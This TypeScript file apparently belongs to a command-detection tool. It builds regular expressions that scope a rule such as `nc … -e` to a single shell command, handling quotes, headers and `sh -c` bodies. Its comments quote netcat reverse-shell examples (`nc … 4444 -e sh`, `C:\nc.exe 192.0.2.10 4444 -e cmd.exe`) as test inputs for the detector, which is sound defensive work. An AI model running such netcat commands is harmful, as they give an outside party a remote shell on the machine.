// An option belongs to the program before it only inside that program's own command (#4283). A rule such
// as `nc[^\n]*\s-e` also reads the `-e` of `nc -z h 22 && echo -e ok`.
//
// A `; ` inside a header value of a row that lost its quotes (`-b sid=a1; csrf=b2 -T f`). No command starts
// with an option or a URL, and `name=value` followed by one of those, by `;` or by `,` is no command
// either. `; VAR=value command` still ends it.
const NEXT_ARGUMENT = String.raw`(?:-|https?:|[\w-]+(?:\.[\w-]+)+[:/])`;
const HEADER_PART = String.raw`(?:[\w.%-]+=(?:[^\s;|&]|&(?![&\s]))*|HttpOnly\b|Secure\b)`;
const HEADER_SEMICOLON =
  String.raw`;(?=[ \t]*(?:-|https?:|(?:charset|boundary)=|` +
  HEADER_PART +
  String.raw`(?:(?<=,)(?=[ \t])|[ \t]*;|[ \t]+` +
  NEXT_ARGUMENT +
  String.raw`)))`;

// One piece of a command. It stops at a pipe, `&&`, `||`, a line end, and at a `;` or `&` that stands
// alone. Quotes (also `\"…\"`), (…), $(…), backticks, redirections (`2>&1`) and a continued line are read
// whole. A `;` or `&` with no space on either side is part of a value (`;type=`, `?a=1&b=2`). A process
// row often lost its quotes, so (…) is read whole: `-A Mozilla/5.0 (X11; Linux) -T f`.
const UNIT =
  String.raw`(?:[^\n|;&"'\\$\x60(]|\([^()\n]*\)|\((?![^()\n]*\))|\\"(?:[^"\\\n]|\\[^"\n])*\\"|"(?:[^"\\\n]|\\.)*"|'[^'\n]*'|"(?!(?:[^"\\\n]|\\.)*")|'(?![^'\n]*')|\\\r?\n|\\.|\\(?![^\n])|\$\([^()\n]*\)|\$(?!\([^()\n]*\))|\x60[^\x60\n]*\x60|\x60(?![^\x60\n]*\x60)|(?<=>)[&|]|&(?=>)|(?<![\s&])&(?![&\s])|(?<!\s);(?!\s|$)|` +
  HEADER_SEMICOLON +
  ")*";

// The end of a quoted program path (`"C:\…\curl.exe" -H …`): read with the name, or every quote after it
// would pair the wrong way round.
const CLOSING_QUOTE = String.raw`(?:(?:\.exe)?\\?["'](?=\s))?`;

// A script given to `sh -c` in quotes. Its end also ends the command inside it: without that, the
// closing quote reads as an opening one and pairs across the next `&&` (#4288). It counts only when a
// separator or a redirection follows. Anything else there goes on with the same command: `'\''`,
// `"nc "$H" 4444"`, `sh -c 'nc "$@"' x host 4444 -e sh`, and a row that lost the quotes of its arguments
// (`sh -c "C:\nc.exe" 192.0.2.10 4444 -e cmd.exe`). `$(…)` and backticks that hold a `"` are not read,
// and few flags are allowed before `-c`, so a long line is read in linear time.
const SHELL_BODY =
  /\b(?:ba|z|k|da|a)?sh(?:[ \t]+-[a-z]+){0,4}?[ \t]+-[a-z]*c[ \t]+(?:"(?:[^"\\$\x60\n]|\\[^\n]|\$\([^()"\n]*\)|\$(?!\()|\x60[^\x60"\n]*\x60)*"|'[^'\n]*')(?=[ \t]*(?:$|[\r\n;|&)]|\d?>))/gi;

/** The opening and closing quote of each such script, in order. */
function shellBodies(text: string): [number, number][] {
  return [...text.matchAll(SHELL_BODY)].map((m) => [
    m.index + m[0].search(/["']/),
    m.index + m[0].length - 1,
  ]);
}

/**
 * `whole` (program … option) read only from a `program` word to the end of that program's command.
 * `source` and `flags` are the pattern as written. Only `.test` is scoped.
 */
export class OneCommandRegExp extends RegExp {
  static get [Symbol.species](): RegExpConstructor {
    return RegExp;
  }

  constructor(
    private readonly program: string,
    private readonly whole: { test(text: string): boolean },
    source: string,
    flags = "i",
  ) {
    super(source, flags);
  }

  override test(text: string): boolean {
    const rest = new RegExp(UNIT, "y");
    let done = 0;
    const bodies = shellBodies(text);
    let body = 0;
    for (const match of text.matchAll(new RegExp(this.program + CLOSING_QUOTE, "gi"))) {
      // A program word inside a command already read was read with it.
      if (match.index < done) continue;
      rest.lastIndex = match.index + match[0].length;
      while (body < bodies.length && bodies[body][1] <= match.index) body++;
      const inBody = body < bodies.length && match.index > bodies[body][0];
      rest.exec(inBody ? text.slice(0, bodies[body][1]) : text);
      done = rest.lastIndex;
      if (this.whole.test(text.slice(match.index, done))) return true;
    }
    return false;
  }
}
